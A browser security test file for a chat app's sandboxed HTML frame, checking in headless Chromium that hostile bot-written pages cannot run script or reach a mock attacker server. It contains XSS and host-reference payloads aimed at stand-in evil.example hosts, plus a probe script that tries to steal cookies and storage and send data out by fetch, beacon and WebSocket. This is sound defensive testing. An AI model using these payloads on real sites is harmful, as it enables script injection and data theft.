// @vitest-environment node
/**
 * Runs hostile pages (attacks.ts) through the real frame document, in a real
 * Chromium, under the policy the app ships. Skipped unless BOTYARD_BROWSER=1,
 * because it needs `chromium` on the PATH:
 *
 *   BOTYARD_BROWSER=1 pnpm --filter @botyard/web exec vitest run src/features/chat/htmlFrame/frame.browser.test.ts
 *
 * What counts as a break-out:
 * - any script the page wrote running (it would post `{pwned:1}` to the app);
 * - any connection to the attacker's server, or even a DNS lookup of its name
 *   (read from Chromium's own network log, so blocked-in-the-renderer is
 *   told apart from reached-the-network);
 * - the frame, a new tab or the whole tab ending up at the attacker's address.
 */
import { spawn, type ChildProcess } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { fileURLToPath } from "node:url";
import { build } from "vite";
import { buildPolicy } from "../../../../csp.ts";
import { ATTACKS as BUILT_IN, type Attack } from "./attacks.ts";
import { FRAME_POLICY, FRAME_SANDBOX, FRAME_SCRIPT_HASH } from "./document.ts";

/** The app's own code for building a frame, bundled for the test page, so the browser under test sanitises with its own parser. */
async function frameLibrary(): Promise<string> {
  const result = await build({
    configFile: false,
    logLevel: "silent",
    build: { write: false, minify: false, lib: { entry: fileURLToPath(new URL("./document.ts", import.meta.url)), formats: ["iife"], name: "BotyardFrame" } },
  });
  const output = (Array.isArray(result) ? result[0]! : result) as unknown as { output: { code?: string }[] };
  return output.output.map((chunk) => chunk.code ?? "").join("\n");
}

const enabled = process.env.BOTYARD_BROWSER === "1";

/**
 * More hostile pages to try, without editing attacks.ts: BOTYARD_FRAME_ATTACKS=<file.json> holding
 * `[{ "name": "...", "html": "<img src='{EVIL}/x'>", "click": false }]`. `{EVIL}` becomes the attacker's
 * address for that case, and `{X}` a script that reports to the app and calls the attacker if it ever runs.
 */
interface RawAttack {
  name: string;
  html: string;
  click?: boolean;
}
const fromJson = (attack: RawAttack): Attack => ({
  name: attack.name,
  html: (evil: string) =>
    attack.html.replaceAll("{EVIL}", evil).replaceAll("{X}", `parent.postMessage({pwned:1},'*');top.postMessage({pwned:1},'*');new Image().src='${evil}/ran';fetch('${evil}/ran')`),
  ...(attack.click ? { click: true } : {}),
});
const extra: Attack[] = process.env.BOTYARD_FRAME_ATTACKS ? (JSON.parse(readFileSync(process.env.BOTYARD_FRAME_ATTACKS, "utf8")) as RawAttack[]).map(fromJson) : [];
/** Pages that security reviewers tried against the pipeline, kept so they stay tried. */
const reviewed: Attack[] = (JSON.parse(readFileSync(fileURLToPath(new URL("./attacks.reviewed.json", import.meta.url)), "utf8")) as RawAttack[]).map(fromJson);
const ATTACKS: Attack[] = [...BUILT_IN, ...reviewed, ...extra];
const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

interface Run {
  /** Messages the embedding page received, by case index ("-1": from a window that is not one of the frames). */
  messages: Record<string, unknown[]>;
  /** Requests that reached the attacker's server. */
  hits: string[];
  /** Connections opened to the attacker's server, with or without a request. */
  connections: number;
  /** Case indices whose attacker hostname appears anywhere in Chromium's network log. */
  networked: Set<number>;
  /** Addresses of every page-level target at the end (tabs opened or navigated). */
  targets: string[];
  /** What a script reports when one is allowed to run in the same sandbox (see `probe`). */
  probe: Record<string, unknown> | undefined;
  /** Where the probe's frame ended up after trying to navigate itself away. */
  probeHits: string[];
  /** What the sanitiser, run in the browser, made of each entry of SANITISE. */
  sanitized: Record<string, string | null>;
}

const pixel = "data:image/png;base64,iVBORw0KGgo=";
/** Inputs for the sanitiser's own checks. Run in the browser: the test DOM is not a real parser. */
const SANITISE: Record<string, string> = {
  chart:
    '<style>.bar{fill:var(--chart-1)}</style><h2 class="t">Q3</h2><table><tr><th scope="col">A</th><td colspan="2">1</td></tr></table>' +
    '<svg viewBox="0 0 100 40" width="100%"><defs><linearGradient id="g"><stop offset="0" stop-color="red"/></linearGradient></defs>' +
    '<rect class="bar" x="0" y="10" width="20" height="30" fill="url(#g)"/><text x="2" y="8" font-size="6" text-anchor="start">A</text><path d="M0 0L10 10" stroke="currentColor" stroke-width="2"/></svg>' +
    '<button type="button" disabled>Go</button><input type="range" min="0" max="10" value="3"><details open><summary>More</summary>x</details>',
  runnable:
    '<script>x</script><img src=x onerror=x><svg onload=x><script>x</script><a href="javascript:x">j</a></svg><iframe srcdoc="<script>x</script>"></iframe><object data="x"></object><embed src="x"><math><mi>x</mi></math><div onclick=x style="color:red">kept</div>',
  hosts: [
    '<link rel="prerender" href="https://a.evil.example/">', '<link rel="dns-prefetch" href="//b.evil.example">', '<meta http-equiv="refresh" content="0;url=https://c.evil.example/">',
    '<base href="https://d.evil.example/">', '<iframe src="https://e.evil.example/"></iframe>', '<form action="https://f.evil.example/"><button formaction="https://g.evil.example/">x</button></form>',
    '<img src="https://h.evil.example/x.png" srcset="https://i.evil.example/x 2x">', '<img src="//j.evil.example/x">', '<img src="/api/auth/me/picture">',
    '<video src="https://k.evil.example/v" poster="https://l.evil.example/p"></video>', '<a href="https://m.evil.example/" ping="https://n.evil.example/">x</a>',
    '<svg><image href="https://o.evil.example/i"/><use href="https://p.evil.example/s.svg#a"/><a xlink:href="https://q.evil.example/">t</a></svg>',
    '<table background="https://r.evil.example/"><td background="https://s.evil.example/">x</td></table>', '<input type="image" src="https://t.evil.example/">',
    '<blockquote cite="https://u.evil.example/">q</blockquote>', '<span data-botyard-link="https://v.evil.example/">x</span>', '<map name="m"><area href="https://w.evil.example/"></map>',
  ].join(""),
  carried: `<img src="${pixel}" alt="p" width="10"><svg><image href="${pixel}" width="5" height="5"/><use href="#shape"/></svg><a href="#top">up</a><img src="data:text/html,<script>x</script>">`,
  link: '<a href="https://example.com/report?q=1" target="_blank" style="color:blue">Report</a>',
  smuggled:
    '<svg><style><g/>&lt;meta http-equiv="refresh" content="0;url=https://x.evil.example/"&gt;</style><style>.a{fill:red}</style></svg>' +
    '<style>@media (width <= 600px){.b{color:red}} .c::before{content:"a < b"}</style><style>.d{}</style><style>x<img src=x onerror=alert(1)></style>',
  inputs: '<input type="file"><input type="password" value="x"><input type="submit" value="Go"><input type="image" alt="i"><input type="hidden" value="h"><input type="range" min="0" max="5"><input type="checkbox" checked>',
  clobber: '<img id="documentElement"><form id="parent"></form><a id="location" name="cookie">x</a><input name="closest">',
};

let run: Run;
const cleanup: (() => Promise<void> | void)[] = [];

const listen = (server: Server) => new Promise<number>((resolve) => server.listen(0, "127.0.0.1", () => resolve((server.address() as AddressInfo).port)));

/** A script that, allowed to run inside the sandbox, tries everything the sandbox should stop and reports what happened. */
const probeScript = (app: string, evil: string) => `
(async () => {
  const out = {};
  const attempt = async (name, fn) => { try { out[name] = await fn(); } catch (error) { out[name] = "blocked: " + error.name; } };
  await attempt("origin", () => self.origin);
  await attempt("cookie", () => document.cookie);
  await attempt("localStorage", () => localStorage.getItem("secret"));
  await attempt("sessionStorage", () => sessionStorage.length);
  await attempt("indexedDB", () => new Promise((resolve, reject) => { const r = indexedDB.open("x"); r.onsuccess = () => resolve("opened"); r.onerror = () => reject(r.error); }));
  await attempt("parentDocument", () => parent.document.title);
  await attempt("parentLocation", () => parent.location.href);
  await attempt("parentStorage", () => parent.localStorage.getItem("secret"));
  await attempt("appSecret", async () => (await fetch("${app}/secret", { credentials: "include" })).text());
  await attempt("appSecretNoCors", async () => (await fetch("${app}/secret", { credentials: "include", mode: "no-cors" })).type);
  await attempt("evilFetch", async () => (await fetch("${evil}/fetch")).status);
  await attempt("beacon", () => navigator.sendBeacon("${evil}/beacon", "x"));
  await attempt("websocket", () => new Promise((resolve) => { const s = new WebSocket("${evil.replace("http", "ws")}/ws"); s.onopen = () => resolve("open"); s.onerror = () => resolve("error"); }));
  await attempt("image", () => new Promise((resolve) => { const i = new Image(); i.onload = () => resolve("loaded"); i.onerror = () => resolve("error"); i.src = "${evil}/probe-img"; }));
  await attempt("webrtc", () => { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:${new URL(evil).host}" }] }); pc.createDataChannel("x"); return pc.createOffer().then((o) => pc.setLocalDescription(o)).then(() => "started"); });
  await attempt("open", () => String(window.open("${evil}/open")));
  await attempt("topNavigation", () => { top.location = "${evil}/topnav"; return "assigned"; });
  await attempt("alert", () => { alert("x"); return "returned"; });
  await attempt("serviceWorker", () => navigator.serviceWorker.register("/sw.js").then(() => "registered"));
  await attempt("clipboard", () => navigator.clipboard.readText());
  await attempt("geolocation", () => new Promise((resolve) => navigator.geolocation.getCurrentPosition(() => resolve("allowed"), (e) => resolve("denied: " + e.message))));
  parent.postMessage({ probe: out }, "*");
  // Last: try to leave. The app's frame-src must stop this.
  setTimeout(() => { location.href = "${evil}/selfnav"; }, 50);
})();`;

beforeAll(async () => {
  if (!enabled) return;
  const hits: string[] = [];
  let connections = 0;
  const evil = createServer((req, res) => {
    hits.push(`${req.headers.host}${req.url}`);
    res.writeHead(200, { "access-control-allow-origin": "*", "content-type": req.url?.endsWith(".js") ? "text/javascript" : "text/plain" });
    res.end(req.url?.endsWith(".js") ? "parent.postMessage({pwned:1},'*')" : "ok");
  });
  evil.on("connection", () => connections++);
  const evilPort = await listen(evil);
  const evilFor = (index: number | string) => `http://c${index}.evil.test:${evilPort}`;

  const policy = buildPolicy({ scriptHashes: [FRAME_SCRIPT_HASH], connect: [] });
  let appOrigin = "";
  const library = await frameLibrary();
  // BOTYARD_FRAME_RAW=1 skips the sanitiser, to see what the sandbox and the policy hold on their own.
  const raw = process.env.BOTYARD_FRAME_RAW === "1";
  const pages = ATTACKS.map((attack, index) => attack.html(evilFor(index)));
  const page = (csp: string, script: string) =>
    `<!doctype html><html><head><meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${csp}"><title>app</title></head><body><script src="${script}"></script></body></html>`;
  const parentScript = `
    localStorage.setItem("secret", "TOPSECRET");
    window.__messages = {};
    fetch("/cases.json").then((r) => r.json()).then((cases) => {
      const frames = cases.map((html, index) => {
        const doc = ${raw ? 'BotyardFrame.frameDocument(html, "light")' : 'BotyardFrame.buildFrame(html, "light")'};
        if (doc === null) window.__unsanitised = (window.__unsanitised ?? 0) + 1;
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", ${JSON.stringify(FRAME_SANDBOX)});
        frame.dataset.case = String(index);
        frame.style.cssText = "display:block;width:420px;height:110px;border:0";
        frame.srcdoc = doc ?? "";
        document.body.append(frame);
        return frame;
      });
      addEventListener("message", (event) => {
        const index = frames.findIndex((frame) => frame.contentWindow === event.source);
        (window.__messages[index] ??= []).push(event.data);
      });
      window.__ready = true;
    });`;
  // A page with no script policy of its own, to ask: if a script DID run in the sandbox, what could it do?
  const probeParent = () => `
    localStorage.setItem("secret", "TOPSECRET");
    const frame = document.createElement("iframe");
    frame.setAttribute("sandbox", ${JSON.stringify(FRAME_SANDBOX)});
    // The frame's real policy, except that this one script is let through: "suppose a script got past it".
    frame.srcdoc = ${JSON.stringify(`<!doctype html><meta http-equiv="Content-Security-Policy" content="${FRAME_POLICY.replace(/script-src [^;]+/, "script-src 'unsafe-inline'")}"><body><script>__PROBE__</script>`)}.replace("__PROBE__", ${JSON.stringify(probeScript("__APP__", evilFor("probe")))}.replaceAll("__APP__", location.origin));
    addEventListener("message", (event) => { if (event.source === frame.contentWindow && event.data && event.data.probe) window.__probe = event.data.probe; });
    document.body.append(frame);`;
  const app = createServer((req, res) => {
    const url = new URL(req.url ?? "/", "http://x");
    const send = (type: string, body: string, headers: Record<string, string> = {}) => {
      res.writeHead(200, { "content-type": type, ...headers });
      res.end(body);
    };
    if (url.pathname === "/") return send("text/html", page(policy, "/frame-lib.js\"></script><script src=\"/parent.js"), { "set-cookie": "session=TOPSECRET; Path=/; SameSite=Lax" });
    if (url.pathname === "/frame-lib.js") return send("text/javascript", library);
    if (url.pathname === "/parent.js") return send("text/javascript", parentScript);
    if (url.pathname === "/cases.json") return send("application/json", JSON.stringify(pages));
    if (url.pathname === "/probe") return send("text/html", page("frame-src 'none'", "/probe.js"), { "set-cookie": "session=TOPSECRET; Path=/; SameSite=Lax" });
    if (url.pathname === "/probe.js") return send("text/javascript", probeParent());
    if (url.pathname === "/secret") return send("text/plain", req.headers.cookie?.includes("TOPSECRET") ? "TOPSECRET" : "no cookie");
    res.writeHead(404).end();
  });
  const appPort = await listen(app);
  appOrigin = `http://localhost:${appPort}`;
  cleanup.push(() => new Promise<void>((resolve) => evil.close(() => resolve())), () => new Promise<void>((resolve) => app.close(() => resolve())));
  evil.closeAllConnections?.();

  const profile = mkdtempSync(join(tmpdir(), "botyard-frame-"));
  const netLog = join(profile, "netlog.json");
  const debugPort = 9400 + Math.floor(Math.random() * 500);
  const { TMPDIR: _tmp, ...env } = process.env;
  const chrome: ChildProcess = spawn(
    "chromium",
    ["--headless=new", "--disable-gpu", "--no-first-run", `--user-data-dir=${profile}`, `--remote-debugging-port=${debugPort}`,
      "--host-resolver-rules=MAP *.evil.test 127.0.0.1", `--log-net-log=${netLog}`, "--window-size=900,900", "about:blank"],
    { stdio: "ignore", env },
  );
  cleanup.push(() => {
    chrome.kill("SIGKILL");
    rmSync(profile, { recursive: true, force: true });
  });

  let version: { webSocketDebuggerUrl: string } | undefined;
  for (let i = 0; i < 75 && !version; i++) {
    await sleep(200);
    version = await fetch(`http://127.0.0.1:${debugPort}/json/version`).then((r) => r.json() as Promise<{ webSocketDebuggerUrl: string }>).catch(() => undefined);
  }
  if (!version) throw new Error("Chromium did not start.");
  const socket = new WebSocket(version.webSocketDebuggerUrl);
  await new Promise((resolve, reject) => {
    socket.onopen = resolve;
    socket.onerror = reject;
  });
  let seq = 0;
  const waiting = new Map<number, (message: { result?: any; error?: { message: string } }) => void>();
  socket.onmessage = (event) => {
    const message = JSON.parse(String(event.data));
    const done = waiting.get(message.id);
    if (done) {
      waiting.delete(message.id);
      done(message);
    }
  };
  const send = (method: string, params: object = {}, sessionId?: string) =>
    new Promise<any>((resolve, reject) => {
      const id = ++seq;
      waiting.set(id, (message) => (message.error ? reject(new Error(`${method}: ${message.error.message}`)) : resolve(message.result)));
      socket.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
    });
  const open = async (url: string) => {
    const { targetId } = await send("Target.createTarget", { url: "about:blank" });
    const { sessionId } = await send("Target.attachToTarget", { targetId, flatten: true });
    await send("Page.enable", {}, sessionId);
    await send("Page.navigate", { url }, sessionId);
    const evaluate = async (expression: string) => (await send("Runtime.evaluate", { expression, returnByValue: true, awaitPromise: true }, sessionId)).result.value;
    return { sessionId, evaluate };
  };

  // --- The attacks, all in one page, each in its own frame -----------------------------------
  const tab = await open(`${appOrigin}/`);
  for (let i = 0; i < 100 && !(await tab.evaluate("window.__ready === true")); i++) await sleep(100);
  await sleep(2500);
  const clicks: object[] = [];
  for (const [index, attack] of ATTACKS.entries()) {
    if (!attack.click) continue;
    await tab.evaluate(`document.querySelector('[data-case="${index}"]').scrollIntoView({ block: "center" })`);
    // Input is hit-tested against what was last drawn, so let the scroll be drawn first.
    await sleep(120);
    const box = await tab.evaluate(`(() => { const r = document.querySelector('[data-case="${index}"]').getBoundingClientRect(); return { x: r.left, y: r.top }; })()`);
    clicks.push({ index, ...box });
    // The frame document has an 8px gutter; the bait is at its top-left, 240 by 80.
    for (const type of ["mousePressed", "mouseReleased"]) {
      await send("Input.dispatchMouseEvent", { type, x: box.x + 60, y: box.y + 40, button: "left", clickCount: 1 }, tab.sessionId);
    }
    await sleep(150);
  }
  await sleep(2000);
  const messages = (await tab.evaluate("window.__messages")) as Record<string, unknown[]>;
  // The sanitiser must work in the browser under test: a page it refused to build would hide a failure as "nothing happened".
  expect(await tab.evaluate("window.__unsanitised ?? 0")).toBe(0);
  const stillThere = await tab.evaluate("document.title + '|' + location.href");
  expect(stillThere).toBe(`app|${appOrigin}/`);

  // --- What a script could do if one ever ran in the sandbox ----------------------------------
  const probeTab = await open(`${appOrigin}/probe`);
  let probe: Record<string, unknown> | undefined;
  for (let i = 0; i < 150 && !probe; i++) {
    await sleep(100);
    probe = await probeTab.evaluate("window.__probe");
  }
  await sleep(1500);

  const sanitized = (await tab.evaluate(`(() => { const inputs = ${JSON.stringify(SANITISE)}; return Object.fromEntries(Object.entries(inputs).map(([k, v]) => [k, BotyardFrame.sanitizeFrameHtml(v)])); })()`)) as Record<string, string | null>;

  const targets = ((await send("Target.getTargets")).targetInfos as { type: string; url: string }[]).filter((t) => t.type === "page").map((t) => t.url);
  // Closing the browser makes it write out its network log.
  await send("Browser.close").catch(() => undefined);
  await new Promise((resolve) => chrome.once("exit", resolve));
  const log = readFileSync(netLog, "utf8");
  const networked = new Set([...log.matchAll(/\bc(\d+)\.evil\.test/g)].map((m) => Number(m[1])));
  const probeHits = hits.filter((hit) => hit.startsWith("cprobe."));
  run = { messages, hits: hits.filter((hit) => !hit.startsWith("cprobe.")), connections, networked, targets, probe, probeHits, sanitized };
  // For looking into a failure: BOTYARD_BROWSER_DEBUG=<file> writes what was seen, with the network log lines that name the attacker.
  if (process.env.BOTYARD_BROWSER_DEBUG) {
    const lines = log.split("\n").filter((line) => line.includes("evil.test")).map((line) => line.slice(0, 600));
    writeFileSync(process.env.BOTYARD_BROWSER_DEBUG, JSON.stringify({ ...run, networked: [...networked], lines, clicks }, null, 1));
  }
}, 180_000);

afterAll(async () => {
  for (const fn of cleanup.reverse()) await fn();
});

describe.skipIf(!enabled)("a bot's HTML in the sandboxed frame (real Chromium)", () => {
  it("runs the frame's own script: every frame reports its height", () => {
    for (const index of ATTACKS.keys()) {
      const sizes = (run.messages[index] ?? []).filter((m: any) => m?.botyardFrame === "size");
      expect(sizes.length, `case ${index} (${ATTACKS[index]!.name}) never reported a height`).toBeGreaterThan(0);
    }
  });

  it.each(ATTACKS.map((attack, index) => [index, attack.name] as const))("case %i: %s — runs no script and reaches no network", (index) => {
    const posted = JSON.stringify(run.messages[index] ?? []);
    expect(posted).not.toContain("pwned");
    expect(run.networked.has(index), "its attacker hostname shows up in the browser's network log").toBe(false);
    expect(run.hits.filter((hit) => hit.startsWith(`c${index}.`))).toEqual([]);
    // Only the kinds of message the frame's own script sends.
    for (const message of (run.messages[index] ?? []) as any[]) expect(["size", "link", "expand"]).toContain(message?.botyardFrame);
  });

  it("lets nothing through overall", () => {
    expect(run.hits).toEqual([]);
    expect(JSON.stringify(run.messages)).not.toContain("pwned");
    // No message came from a window that is not one of the frames (a nested frame or popup talking to the app).
    expect(run.messages["-1"] ?? []).toEqual([]);
    // No tab was opened or navigated to the attacker.
    expect(run.targets.filter((url) => url.includes("evil.test"))).toEqual([]);
  });

  it("hands a clicked link to the app instead of following it", () => {
    const linkCase = ATTACKS.findIndex((a) => a.name === "link to attacker");
    expect(run.messages[linkCase]).toContainEqual({ botyardFrame: "link", href: expect.stringMatching(/^http:\/\/c\d+\.evil\.test:\d+\/link$/) });
    for (const name of ["link to attacker, new tab", "link to attacker, whole tab", "link to attacker, parent", "download link", "svg link"]) {
      const index = ATTACKS.findIndex((a) => a.name === name);
      expect((run.messages[index] as any[]).some((m) => m?.botyardFrame === "link"), name).toBe(true);
    }
  });

  it("would hold even if a script ran: the sandbox alone keeps it from the app, and the app's policy keeps it from leaving", () => {
    const probe = run.probe!;
    expect(probe).toBeDefined();
    // An origin of its own: none of the app's state.
    expect(probe.origin).toBe("null");
    for (const key of ["cookie", "localStorage", "sessionStorage", "parentDocument", "parentLocation", "parentStorage", "serviceWorker"]) {
      expect(String(probe[key]), key).toMatch(/^blocked: /);
    }
    // It cannot read the app's signed-in responses: no cookie is sent, and the answer is not readable anyway.
    expect(String(probe.appSecret)).toMatch(/^blocked: /);
    expect(String(probe.appSecretNoCors)).toMatch(/^blocked: /);
    // No new windows, no navigating the tab, no dialogs.
    expect(probe.open).toBe("null");
    expect(String(probe.topNavigation)).toMatch(/^blocked: /);
    expect(String(probe.clipboard)).toMatch(/^blocked: /);
    expect(String(probe.geolocation)).toMatch(/denied|blocked/);
    // The frame's policy still applies to it: no request of any kind reached the attacker,
    // and the app's policy kept it from navigating itself away.
    expect(String(probe.evilFetch)).toMatch(/^blocked: /);
    expect(probe.image).toBe("error");
    expect(probe.websocket).toMatch(/error|blocked/);
    expect(run.probeHits).toEqual([]);
  });

  describe("what survives sanitising", () => {
    const out = (name: keyof typeof SANITISE) => run.sanitized[name]!;

    it("works at all in this browser", () => {
      for (const value of Object.values(run.sanitized)) expect(value).not.toBeNull();
    });

    it("keeps structure, styles, tables, controls and SVG charts", () => {
      for (const kept of ["<style>.bar{fill:var(--chart-1)}</style>", 'viewBox="0 0 100 40"', 'fill="url(#g)"', "<linearGradient", 'stop-color="red"', 'text-anchor="start"', 'stroke-width="2"',
        '<th scope="col">', 'colspan="2"', "<button", 'type="range"', "<details open", "<summary>"]) {
        expect(out("chart"), kept).toContain(kept);
      }
    });

    it("drops everything that can run", () => {
      expect(out("runnable")).not.toMatch(/script|onerror|onload|onclick|javascript:|iframe|object|embed|<math/i);
      expect(out("runnable")).toContain('<div style="color:red">kept</div>');
    });

    it("drops everything that can name a host", () => {
      // The one real link (to m.) is kept as data for the app; no other trace of any host remains in markup the browser acts on.
      const withoutLinkData = out("hosts").replace(/data-botyard-link="[^"]*"/g, "");
      expect(withoutLinkData).not.toMatch(/evil\.example|\/api\/|href=|srcset|ping|action|background|poster|cite/);
      expect(out("hosts").match(/data-botyard-link="([^"]*)"/g)).toEqual(['data-botyard-link="https://m.evil.example/"', 'data-botyard-link="https://q.evil.example/"']);
      // A page cannot write the app's link attribute itself.
      expect(out("hosts")).not.toContain("v.evil.example");
    });

    it("keeps pictures carried in the page and references inside it", () => {
      expect(out("carried")).toContain(`<img src="${pixel}" alt="p" width="10">`);
      expect(out("carried")).toContain(`<image href="${pixel}"`);
      expect(out("carried")).toContain('<use href="#shape">');
      expect(out("carried")).toContain('<a href="#top">up</a>');
      expect(out("carried")).not.toContain("text/html");
    });

    it("turns a link into something the app opens, not the browser", () => {
      expect(out("link")).toBe('<a style="color:blue" data-botyard-link="https://example.com/report?q=1" role="link" tabindex="0">Report</a>');
    });

    it("empties a <style> that holds anything tag-like, and leaves real CSS alone", () => {
      expect(out("smuggled")).not.toMatch(/meta|evil\.example|onerror|<img/);
      expect(out("smuggled")).toContain("<style>.a{fill:red}</style>");
      // Comparison operators and quoted text are ordinary CSS.
      expect(out("smuggled")).toContain('@media (width <= 600px){.b{color:red}} .c::before{content:"a < b"}');
      expect(out("smuggled")).toContain("<style>.d{}</style>");
    });

    it("keeps the harmless kinds of input and turns the rest into plain text boxes", () => {
      expect(out("inputs")).not.toMatch(/type="(file|password|submit|image|hidden)"/);
      expect(out("inputs")).toContain('<input type="range" min="0" max="5">');
      expect(out("inputs")).toContain('<input type="checkbox" checked="">');
    });

    it("does not let ids and names stand in for the document's own properties", () => {
      expect(out("clobber")).not.toMatch(/id="(documentElement|location)"|name=/);
      // Ordinary ids stay as written, so references inside a chart still resolve.
      expect(out("chart")).toContain('<linearGradient id="g">');
    });
  });
});
